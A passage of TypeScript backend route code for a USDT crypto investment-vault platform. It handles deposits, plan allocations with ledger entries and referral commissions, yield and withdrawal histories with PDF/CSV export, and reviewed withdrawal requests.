            message: `On-chain BEP-20 transfer detected for ${deposit.depositUid}. Queued for admin review.`,
            metadata: { depositUid: deposit.depositUid, transactionHash: normalizedHash },
          },
          tx,
        );
      }

      return tx.deposit.update({
        where: { id: deposit.id },
        data: { status: DepositStatus.UNDER_REVIEW },
        include: { submission: true, blockchainTx: true, investment: true },
      });
    });

    // Send Admin Deposit Payment Submitted Alert to cybercrimebimphal9@gmail.com + User Receipt
    sendAdminDepositNotificationEmail({
      stage: 'PAYMENT_SUBMITTED',
      user: {
        publicUid: req.user.publicUid,
        name: req.user.name,
        email: req.user.email,
      },
      deposit: {
        depositUid: updatedDeposit.depositUid,
        requestedAmount: updatedDeposit.requestedAmount.toFixed(2),
        token: updatedDeposit.token,
        network: updatedDeposit.network,
        receivingAddress: updatedDeposit.receivingAddress,
        planCode: updatedDeposit.planCode,
        status: updatedDeposit.status,
        transactionHash: normalizedHash,
        onChainValid: verification.isValid,
      },
    }).catch((err) => console.warn('[Admin Deposit Submitted Email Error]:', err));

    return sendSuccess(res, {
      ...formatDepositRecord(updatedDeposit),
      reviewNotice: BLOCKCHAIN_DEFAULTS.reviewSlaNotice,
    });
  }),
);

// =============================================================================
// 5. INVESTMENTS (/investments)
// =============================================================================
router.get(
  '/portfolio/overview',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const overview = await getConsolidatedPortfolioOverview(prisma, req.userId!);
    return sendSuccess(res, overview);
  }),
);

router.get(
  '/portfolio/performance',
  requireAuth,
  asyncHandler(async (req, res) => {
    const range = String(req.query?.range || '30d').toLowerCase();
    const data = await getPortfolioPerformanceSeries(prisma, req.userId!, range);
    return sendSuccess(res, data);
  }),
);

router.get(
  '/portfolio/activity',
  requireAuth,
  asyncHandler(async (req, res) => {
    const filter = String(req.query?.filter || 'all').toLowerCase();
    const page = Number(req.query?.page || 1);
    const limit = Number(req.query?.limit || 5);
    const data = await getPortfolioUnifiedActivity(prisma, req.userId!, { filter, page, limit });
    return sendSuccess(res, data);
  }),
);

router.get(
  '/portfolio/search',
  requireAuth,
  asyncHandler(async (req, res) => {
    const q = String(req.query?.q || '').trim();
    const data = await searchUserPortalContent(prisma, req.userId!, q);
    return sendSuccess(res, data);
  }),
);

router.get(
  '/investments/plans',
  asyncHandler(async (_req, res) => {
    const plans = await prisma.investmentPlan.findMany({
      where: { isActive: true, isArchived: false },
      orderBy: { minAmount: 'asc' },
    });
    return sendSuccess(res, plans);
  }),
);

router.post(
  '/investments',
  requireAuth,
  asyncHandler(async (req, res) => {
    const runtime = await getRuntimeSettings();
    if (runtime.maintenanceMode) {
      return sendError(
        res,
        'MAINTENANCE_ACTIVE',
        'Platform allocations are temporarily paused during maintenance.',
        503,
      );
    }

    const planCode = String(req.body?.planCode || '')
      .trim()
      .toUpperCase();
    const amountNum = Number(req.body?.amount);

    if (!planCode || !Number.isFinite(amountNum) || amountNum <= 0) {
      return sendError(
        res,
        'VALIDATION_ERROR',
        'Valid vault plan code and positive USDT investment amount are required.',
        400,
      );
    }

    const plan = await prisma.investmentPlan.findUnique({ where: { code: planCode } });
    if (!plan || !plan.isActive || plan.isArchived) {
      return sendError(
        res,
        'INVESTMENT_PLAN_UNAVAILABLE',
        'Selected investment vault plan does not exist or is inactive.',
        404,
      );
    }
    if (plan.isPaused) {
      return sendError(
        res,
        'INVESTMENT_PLAN_PAUSED',
        'New allocations into this vault plan are temporarily paused by administration.',
        409,
      );
    }

    const amountDec = new Prisma.Decimal(amountNum.toFixed(8));
    if (amountDec.lt(plan.minAmount) || amountDec.gt(plan.maxAmount)) {
      return sendError(
        res,
        'INVESTMENT_AMOUNT_OUT_OF_RANGE',
        `Allocation must be between ${plan.minAmount.toFixed(2)} and ${plan.maxAmount.toFixed(2)} USDT.`,
        400,
      );
    }

    const meta = getRequestMeta(req);
    const result = await prisma.$transaction(async (tx) => {
      const wallet = await lockUserWallet(tx, req.userId!, 'USDT');
      if (wallet.availableBalance.lt(amountDec)) {
        throw new ApiError(
          'INSUFFICIENT_AVAILABLE_BALANCE',
          `Insufficient available balance to allocate. Available: ${wallet.availableBalance.toFixed(2)} USDT.`,
          400,
        );
      }

      const rawAvailProfit = (wallet as any).availableProfit ?? new Prisma.Decimal(0);
      const availProfit = Prisma.Decimal.min(wallet.availableBalance, rawAvailProfit);
      const availPrincipal = Prisma.Decimal.max(
        new Prisma.Decimal(0),
        wallet.availableBalance.minus(availProfit),
      );
      const profitUsed = amountDec.gt(availPrincipal)
        ? amountDec.minus(availPrincipal)
        : new Prisma.Decimal(0);
      const nextAvailableProfit = Prisma.Decimal.max(
        new Prisma.Decimal(0),
        availProfit.minus(profitUsed),
      );

      const now = new Date();
      const maturityDate = new Date(now.getTime() + plan.durationDays * 86400_000);
      const investmentUid = await nextReadableUid(tx, 'INV', true);
      const totalEquity = wallet.availableBalance
        .plus(wallet.lockedBalance)
        .plus(wallet.investedBalance);

      const investment = await tx.investment.create({
        data: {
          investmentUid,
          userId: req.userId!,
          depositId: null,
          planId: plan.id,
          principalAmount: amountDec,
          asset: 'USDT',
          startDate: now,
          maturityDate,
          interestModel: plan.interestModel,
          interestRate: plan.interestRate,
          yieldSchedule: (plan as any).yieldSchedule || 'WEEKDAYS_ONLY',
          interestAmount: new Prisma.Decimal(0),
          status: InvestmentStatus.ACTIVE,
          termsSnapshot: {
            code: plan.code,
            name: plan.name,
            durationDays: plan.durationDays,
            calculationFrequency: plan.calculationFrequency,
            supportedAssets: plan.supportedAssets,
            supportedNetworks: plan.supportedNetworks,
            minProfitWithdrawal: plan.minProfitWithdrawal?.toString() ?? '20.00000000',
            totalReturnRate: plan.totalReturnRate?.toString() ?? plan.interestRate.toString(),
            autoYieldEnabled: plan.autoYieldEnabled,
            yieldSchedule: (plan as any).yieldSchedule || 'WEEKDAYS_ONLY',
            indicativeMinRate: plan.indicativeMinRate?.toString() || plan.interestRate.toString(),
            indicativeMaxRate: plan.indicativeMaxRate?.toString() || plan.interestRate.toString(),
            maxCumulativeYieldRate: plan.maxCumulativeYieldRate?.toString() || null,
            yieldCreditPolicy: plan.yieldCreditPolicy,
            termsText: plan.termsText || null,
          },
        },
        include: { plan: true, interestRecords: true },
      });

      await seedScheduleRowsForInvestment(tx, investment, plan);

      const debitUid = await nextReadableUid(tx, 'LED', true);
      await tx.ledgerEntry.create({
        data: {
          ledgerUid: debitUid,
          userId: req.userId!,
          walletId: wallet.id,
          transactionType: LedgerTransactionType.VAULT_ALLOCATION,
          direction: LedgerDirection.DEBIT,
          asset: 'USDT',
          amount: amountDec,
          balanceBefore: totalEquity,
          balanceAfter: totalEquity.minus(amountDec),
          referenceType: 'WALLET_AVAILABLE',
          referenceId: investmentUid,
          idempotencyKey: `vault:alloc:debit:${investment.id}`,
          description: `Locked ${amountDec.toFixed(2)} USDT from Available Balance into ${plan.name}`,
          createdById: req.userId!,
        },
      });

      const creditUid = await nextReadableUid(tx, 'LED', true);
      await tx.ledgerEntry.create({
        data: {
          ledgerUid: creditUid,
          userId: req.userId!,
          walletId: wallet.id,
          transactionType: LedgerTransactionType.VAULT_ALLOCATION,
          direction: LedgerDirection.CREDIT,
          asset: 'USDT',
          amount: amountDec,
          balanceBefore: totalEquity.minus(amountDec),
          balanceAfter: totalEquity,
          referenceType: 'INVESTMENT',
          referenceId: investmentUid,
          idempotencyKey: `vault:alloc:credit:${investment.id}`,
          description: `Principal locked (${plan.durationDays}d until ${maturityDate.toISOString().slice(0, 10)}) in ${investmentUid}`,
          createdById: req.userId!,
        },
      });

      await tx.wallet.update({
        where: { id: wallet.id },
        data: {
          availableBalance: wallet.availableBalance.minus(amountDec),
          availableProfit: nextAvailableProfit,
          investedBalance: wallet.investedBalance.plus(amountDec),
          version: { increment: 1 },
        },
      });

      await distributeMultiLevelReferralCommission(tx, {
        investmentId: investment.id,
        investmentUid: investment.investmentUid,
        investorUserId: req.userId!,
        principalAmount: amountDec,
        meta,
      });

      await recordAudit(
        {
          adminId: req.userId!,
          actorRole: req.user.role,
          action: AuditAction.INVESTMENT_ACTIVATED,
          targetType: 'INVESTMENT',
          targetId: investmentUid,
          newValue: {
            planCode: plan.code,
            principalAmount: amountDec.toFixed(2),
            durationDays: plan.durationDays,
            maturityDate: maturityDate.toISOString(),
          },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: req.userId!,
          eventType: NotificationEventType.INVESTMENT_ACTIVATED,
          title: 'Vault Principal Locked',
          message: `${amountDec.toFixed(2)} USDT locked in ${plan.name} (${investmentUid}) until ${maturityDate.toISOString().slice(0, 10)}.`,
          metadata: { investmentUid, planCode: plan.code },
        },
        tx,
      );

      return investment;
    });

    invalidateUserPortfolioCache(req.userId);
    return sendSuccess(res, result, 201);
  }),
);

router.get(
  '/investments/portfolio-summary',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const summary = await getUserInvestmentPortfolioSummary(prisma, req.userId!, {
      range: req.query?.range ? String(req.query.range) : undefined,
      dateFrom: req.query?.dateFrom ? String(req.query.dateFrom) : undefined,
      dateTo: req.query?.dateTo ? String(req.query.dateTo) : undefined,
    });
    return sendSuccess(res, summary);
  }),
);

router.get(
  '/investments/interest-history',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'creditedAt',
      allowedSortFields: ['creditedAt', 'amount', 'periodKey'],
    });
    const where: Prisma.InterestRecordWhereInput = { userId: req.userId! };
    if (pq.q) {
      where.OR = [
        { interestUid: { contains: pq.q } },
        { periodKey: { contains: pq.q } },
        { investment: { is: { investmentUid: { contains: pq.q } } } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.creditedAt = createdRange;

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.interestRecord.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: {
          investment: {
            select: {
              investmentUid: true,
              principalAmount: true,
              interestModel: true,
              interestRate: true,
            },
          },
        },
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.interestRecord.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.interestRecord.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        investment: {
          select: {
            investmentUid: true,
            principalAmount: true,
            interestModel: true,
            interestRate: true,
          },
        },
      },
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Yield Credit History Report',
        subtitle: 'Personal Vault Profit Distributions',
        reportType: 'USER_YIELD_HISTORY',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: `navrix-yield-${req.user.publicUid}`,
        columns: [
          { header: 'Interest ID', width: 105, value: (r) => r.interestUid },
          { header: 'Investment ID', width: 105, value: (r) => r.investment?.investmentUid || '—' },
          { header: 'Period Key', width: 95, value: (r) => r.periodKey },
          {
            header: 'Principal',
            width: 90,
            align: 'right',
            value: (r) => formatPdfAmount(r.principalSnapshot, 'USDT'),
          },
          {
            header: 'Rate',
            width: 70,
            align: 'right',
            value: (r) => `${Number(r.rateApplied).toFixed(2)}%`,
          },
          {
            header: 'Credited Yield',
            width: 95,
            align: 'right',
            value: (r) => `${Number(r.amount) >= 0 ? '+' : ''}${formatPdfAmount(r.amount, 'USDT')}`,
          },
          { header: 'Credited At', width: 120, value: (r) => formatPdfTimestampUtc(r.creditedAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-yield-history');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/investments',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'principalAmount', 'maturityDate', 'status'],
    });
    const where: Prisma.InvestmentWhereInput = { userId: req.userId! };
    if (pq.status && Object.values(InvestmentStatus).includes(pq.status as InvestmentStatus)) {
      where.status = pq.status as InvestmentStatus;
    }
    const invDateRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (invDateRange) {
      where.startDate = invDateRange;
    }
    if (pq.q) {
      where.OR = [
        { investmentUid: { contains: pq.q } },
        { plan: { is: { code: { contains: pq.q } } } },
        { plan: { is: { name: { contains: pq.q } } } },
      ];
    }

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.investment.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: {
          plan: true,
          deposit: { select: { depositUid: true, requestedAmount: true, verifiedAmount: true } },
          interestRecords: { orderBy: { creditedAt: 'desc' } },
          dailySchedules: { orderBy: { dayNumber: 'asc' } },
        },
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.investment.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.investment.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        plan: true,
        deposit: { select: { depositUid: true, requestedAmount: true, verifiedAmount: true } },
        interestRecords: { orderBy: { creditedAt: 'desc' } },
        dailySchedules: { orderBy: { dayNumber: 'asc' } },
      },
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Investment Positions Report',
        subtitle: 'Personal Vault Locks & Maturity Schedule',
        reportType: 'USER_INVESTMENTS_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: `navrix-investments-${req.user.publicUid}`,
        columns: [
          { header: 'Investment ID', width: 105, value: (r) => r.investmentUid },
          { header: 'Vault Plan', width: 140, value: (r) => r.plan?.name || 'Vault Allocation' },
          {
            header: 'Locked Principal',
            width: 95,
            align: 'right',
            value: (r) => formatPdfAmount(r.principalAmount, r.asset || 'USDT'),
          },
          {
            header: 'Credited Yield',
            width: 95,
            align: 'right',
            value: (r) => `+${formatPdfAmount(r.interestAmount, 'USDT')}`,
          },
          { header: 'Start Date', width: 95, value: (r) => formatPdfTimestampUtc(r.startDate) },
          {
            header: 'Maturity Date',
            width: 95,
            value: (r) => formatPdfTimestampUtc(r.maturityDate),
          },
          { header: 'Status', width: 75, value: (r) => r.status },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-investments-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/investments/:id/schedule',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const uidOrId = String(req.params.id);
    const owned = await prisma.investment.findFirst({
      where: {
        userId: req.userId!,
        OR: [{ investmentUid: uidOrId }, { id: uidOrId }],
      },
      select: { id: true },
    });
    if (!owned) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment record was not found.', 404);
    }
    const rawQuery = req.query as Record<string, unknown>;
    const detail = await buildCompleteInvestmentScheduleView(prisma, owned.id, {
      status: rawQuery.status ? String(rawQuery.status) : undefined,
      dateFrom: rawQuery.dateFrom ? String(rawQuery.dateFrom) : undefined,
      dateTo: rawQuery.dateTo ? String(rawQuery.dateTo) : undefined,
    });
    if (!detail) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment record was not found.', 404);
    }
    return sendSuccess(res, detail);
  }),
);

router.get(
  '/investments/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const uidOrId = String(req.params.id);
    const inv = await prisma.investment.findFirst({
      where: {
        userId: req.userId,
        OR: [{ investmentUid: uidOrId }, { id: uidOrId }],
      },
      include: {
        plan: true,
        deposit: true,
        interestRecords: {
          orderBy: { creditedAt: 'desc' },
        },
        dailySchedules: {
          orderBy: { dayNumber: 'asc' },
        },
      },
    });

    if (!inv) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment record was not found.', 404);
    }
    const transactions = await prisma.ledgerEntry.findMany({
      where: {
        userId: req.userId!,
        OR: [
          { referenceId: inv.investmentUid },
          ...(inv.deposit?.depositUid ? [{ referenceId: inv.deposit.depositUid }] : []),
        ],
      },
      orderBy: { createdAt: 'desc' },
      take: 40,
      select: {
        ledgerUid: true,
        transactionType: true,
        direction: true,
        amount: true,
        asset: true,
        balanceAfter: true,
        description: true,
        createdAt: true,
      },
    });
    return sendSuccess(res, { ...inv, transactions });
  }),
);

router.get(
  '/investments/:id/statement',
  requireAuth,
  asyncHandler(async (req, res) => {
    await ensureRecentUserSweep(req.userId!);
    const uidOrId = String(req.params.id);
    const inv = await prisma.investment.findFirst({
      where: {
        userId: req.userId,
        OR: [{ investmentUid: uidOrId }, { id: uidOrId }],
      },
      include: {
        plan: true,
        dailySchedules: { orderBy: { dayNumber: 'asc' } },
      },
    });
    if (!inv) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment record was not found.', 404);
    }
    const rows = inv.dailySchedules || [];
    const pdf = await generateNavrixPdfBuffer({
      title: `Investment Statement — ${inv.investmentUid}`,
      subtitle: `${inv.plan?.name || (inv.termsSnapshot as any)?.name || 'Investment Plan'} · Principal ${formatPdfAmount(inv.principalAmount, inv.asset || 'USDT')}`,
      reportType: 'INVESTMENT_POSITION_STATEMENT',
      generatedBy: `${req.user.name} (${req.user.publicUid})`,
      scopeLabel: `Status: ${inv.status} · Duration: ${inv.plan?.durationDays || (inv.termsSnapshot as any)?.durationDays || 30} Days · Return Target: ${Number(inv.totalReturnRate || inv.interestRate || 0).toFixed(2)}%`,
      appliedFilters: [`Investment=${inv.investmentUid}`],
      totalMatchedRecords: rows.length,
      rows,
      filenamePrefix: `navrix-statement-${inv.investmentUid}`,
      columns: [
        { header: 'Day', width: 45, value: (r) => `Day ${r.dayNumber}` },
        {
          header: 'Scheduled Date',
          width: 115,
          value: (r) => formatPdfTimestampUtc(r.scheduledDate),
        },
        { header: 'Entry Type', width: 130, value: (r) => r.entryType },
        {
          header: 'Rate',
          width: 70,
          align: 'right',
          value: (r) => `${Number(r.scheduledRate).toFixed(2)}%`,
        },
        {
          header: 'Scheduled Yield',
          width: 105,
          align: 'right',
          value: (r) =>
            `${Number(r.scheduledAmount) >= 0 ? '+' : ''}${formatPdfAmount(r.scheduledAmount, 'USDT')}`,
        },
        { header: 'Status', width: 85, value: (r) => r.status },
        { header: 'Settled At', width: 120, value: (r) => formatPdfTimestampUtc(r.settledAt) },
      ],
    });
    return sendPdfResponse(res, pdf, `navrix-statement-${inv.investmentUid}`);
  }),
);

// =============================================================================
// 6. WITHDRAWALS (/withdrawals)
// =============================================================================
// WITHDRAWALS (SUMMARY + LIST + REQUEST + CSV/PDF EXPORT)
// =============================================================================
router.get(
  '/withdrawals/summary',
  requireAuth,
  asyncHandler(async (req, res) => {
    await processDueInvestmentMaturities(req.userId!).catch(() => undefined);
    const runtime = await getRuntimeSettings();
    const summary = await buildWithdrawalSummary(prisma, req.userId!, runtime);
    return sendSuccess(res, summary);
  }),
);

router.get(
  '/withdrawals',
  requireAuth,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 5,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'amount', 'netAmount', 'status'],
    });
    const exportType = String((req.query as Record<string, unknown>)?.export || '')
      .trim()
      .toLowerCase();
    const isCsvExport = exportType === 'csv';
    const rawSource = String((req.query as Record<string, unknown>)?.sourceBucket || '')
      .trim()
      .toUpperCase();

    const where: Prisma.WithdrawalWhereInput = { userId: req.userId! };
    if (pq.status && Object.values(WithdrawalStatus).includes(pq.status as WithdrawalStatus)) {
      where.status = pq.status as WithdrawalStatus;
    }
    if (['PROFIT', 'PRINCIPAL', 'AUTO'].includes(rawSource)) {
      where.sourceBucket = rawSource;
    }
    if (pq.q) {
      where.OR = [
        { withdrawalUid: { contains: pq.q } },
        { destinationAddress: { contains: pq.q } },
        { transactionHash: { contains: pq.q } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.createdAt = createdRange;

    if (!pq.isPaginated && !pq.isPdfExport && !isCsvExport) {
      const items = await prisma.withdrawal.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.withdrawal.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const isAllExport = (pq.isPdfExport || isCsvExport) && pq.exportScope === 'all';
    const take = isAllExport ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip = isAllExport ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.withdrawal.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
    });

    if (isCsvExport) {
      const csv = buildWithdrawalsCsv(items);
      const stamp = new Date().toISOString().slice(0, 10);
      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="navrix-withdrawals-${stamp}.csv"`,
      );
      res.setHeader('Cache-Control', 'no-store');
      return res.status(200).send(csv);
    }

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (rawSource) filters.push(`Source=${formatSourceLabel(rawSource)}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Withdrawal History Report',
        subtitle: 'Personal USDT Payout Requests, Fees & Settlement Hashes',
        reportType: 'USER_WITHDRAWAL_HISTORY',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: `navrix-withdrawals-${req.user.publicUid}`,
        columns: [
          { header: 'Withdrawal ID', width: 92, value: (r) => r.withdrawalUid },
          {
            header: 'Gross',
            width: 72,
            align: 'right',
            value: (r) => formatPdfAmount(r.amount, 'USDT'),
          },
          {
            header: 'Fee',
            width: 58,
            align: 'right',
            value: (r) => formatPdfAmount(r.feeAmount, 'USDT'),
          },
          {
            header: 'Net',
            width: 72,
            align: 'right',
            value: (r) => formatPdfAmount(r.netAmount, 'USDT'),
          },
          {
            header: 'Source',
            width: 65,
            value: (r) => formatSourceLabel(r.sourceBucket),
          },
          { header: 'Destination Wallet', width: 120, value: (r) => r.destinationAddress },
          { header: 'Outbound Tx', width: 115, value: (r) => r.transactionHash || 'Pending' },
          { header: 'Status', width: 72, value: (r) => r.status },
          { header: 'Requested At', width: 88, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-withdrawals-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.post(
  '/withdrawals',
  requireAuth,
  asyncHandler(async (req, res) => {
    const rate = checkWithdrawalRateLimit(req.userId!);
    if (!rate.allowed) {
      return sendError(
        res,
        'RATE_LIMITED',
        `Too many withdrawal requests. Please wait ${rate.retryAfterSeconds}s before trying again.`,
        429,
      );
    }

    const rawIdemKey = String(
      req.headers['idempotency-key'] || req.body?.idempotencyKey || '',
    ).trim();
    const scopedIdemKey = rawIdemKey ? `wdr:${req.userId}:${rawIdemKey.slice(0, 110)}` : '';
    if (scopedIdemKey) {
      const existingIdem = await prisma.idempotencyRecord.findUnique({
        where: { key: scopedIdemKey },
      });
      if (existingIdem && existingIdem.expiresAt > new Date()) {
        return res.status(existingIdem.statusCode).json(existingIdem.responseBody);
      }
    }

    const runtime = await getRuntimeSettings();
    if (runtime.maintenanceMode || !runtime.withdrawalsEnabled) {
      return sendError(
        res,
        'WITHDRAWALS_TEMPORARILY_PAUSED',
        'Withdrawal requests are temporarily paused by platform administration.',
        503,
      );
    }

    const validation = await resolveAndValidateWithdrawalRequest(prisma, {
      userId: req.userId!,
      amount: Number(req.body?.amount),
      network: req.body?.network,
      asset: req.body?.asset,
      platformWalletId: req.body?.platformWalletId,
      payoutWalletId: req.body?.payoutWalletId,
      destinationAddress: req.body?.destinationAddress,
      sourceBucket: req.body?.sourceBucket,
      totpCode: req.body?.totpCode,
      securityPassword: req.body?.securityPassword,
      allowUnregisteredDestinationFallback: false,
      runtime,
    });
    if (!validation.ok) {
      return sendError(
        res,
        validation.code,
        validation.message,
        validation.status,
        validation.details,
      );
    }

    const {
      matchedNetwork,
      storageNetwork,
      destinationAddress,
      amountDecimal,
      sourceBucket,
      feeBreakdown,
    } = validation;

    const created = await prisma.$transaction(async (tx) => {
      await processDueInvestmentMaturities(req.userId!).catch(() => undefined);
      const wallet = await lockUserWallet(tx, req.userId!, 'USDT');
      const allocation = resolveWithdrawalSourceDeduction({
        sourceBucket,
        amount: amountDecimal,
        availableBalance: wallet.availableBalance,
        availableProfit: wallet.availableProfit,
      });
      if (!allocation.ok) {
        throw new ApiError(allocation.code, allocation.message, 400);
      }

      const { profitPortion } = allocation;

      await tx.wallet.update({
        where: { id: wallet.id },
        data: {
          availableBalance: wallet.availableBalance.minus(amountDecimal),
          availableProfit: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.availableProfit.minus(profitPortion),
          ),
          lockedBalance: wallet.lockedBalance.plus(amountDecimal),
          lockedProfit: wallet.lockedProfit.plus(profitPortion),
          pendingWithdrawal: wallet.pendingWithdrawal.plus(amountDecimal),
          version: { increment: 1 },
        },
      });

      const withdrawalUid = await nextReadableUid(tx, 'WDR', true);
      const wdr = await tx.withdrawal.create({
        data: {
          withdrawalUid,
          userId: req.userId!,
          amount: amountDecimal,
          profitPortion,
          sourceBucket,
          feeAmount: feeBreakdown.feeAmount,
          networkFee: feeBreakdown.networkFee,
          netAmount: feeBreakdown.netAmount,
          asset: matchedNetwork.symbol,
          network: storageNetwork,
          destinationAddress,
          status: WithdrawalStatus.PENDING_REVIEW,
        },
      });

      await notifyUser(
        {
          userId: req.userId!,
          eventType: NotificationEventType.WITHDRAWAL_REQUESTED,
          title: 'Withdrawal Request Submitted',
          message: `Your ${formatSourceLabel(sourceBucket).toLowerCase()} withdrawal ${withdrawalUid} (${amountDecimal.toFixed(2)} ${matchedNetwork.symbol} via ${matchedNetwork.standardLabel}; Net: ${feeBreakdown.netAmount.toFixed(2)} ${matchedNetwork.symbol}) has been reserved for review.`,
          metadata: {
            withdrawalUid,
            sourceBucket,
            asset: matchedNetwork.symbol,
            network: storageNetwork,
            feeAmount: feeBreakdown.feeAmount.toFixed(2),
            netAmount: feeBreakdown.netAmount.toFixed(2),
          },
        },
        tx,
      );

      if (scopedIdemKey) {
        const responseBody = {
          success: true,
          data: wdr,
          timestamp: new Date().toISOString(),
        };
        await tx.idempotencyRecord
          .upsert({
            where: { key: scopedIdemKey },
            update: {
              statusCode: 201,
              responseBody: toJsonSafe(responseBody),
              expiresAt: new Date(Date.now() + 24 * 60 * 60 * 1000),
            },
            create: {
              key: scopedIdemKey,
              userId: req.userId!,
              route: 'POST /api/v1/withdrawals',
              statusCode: 201,
              responseBody: toJsonSafe(responseBody),
              expiresAt: new Date(Date.now() + 24 * 60 * 60 * 1000),
            },
          })
          .catch(() => undefined);
      }

      return wdr;
    });

    // Send Admin Withdrawal Request Alert + User Receipt
    sendAdminWithdrawalNotificationEmail({
      user: {
        publicUid: req.user.publicUid,
        name: req.user.name,
        email: req.user.email,
      },
      withdrawal: {
        withdrawalUid: created.withdrawalUid,
        amount: created.amount.toFixed(2),
        asset: created.asset,
        network: created.network,
        destinationAddress: created.destinationAddress,
        status: created.status,
      },
    }).catch((err) => console.warn('[Admin Withdrawal Email Error]:', err));

    invalidateUserPortfolioCache(req.userId);
    return sendSuccess(res, created, 201);
  }),
);

router.get(
  '/withdrawals/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const [w, runtime] = await Promise.all([
      prisma.withdrawal.findFirst({
        where: {
          userId: req.userId,
          OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }],
        },
      }),
      getRuntimeSettings(),
    ]);
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    const { steps, explorerUrl } = buildWithdrawalTimeline(w, runtime.reviewSlaHours);
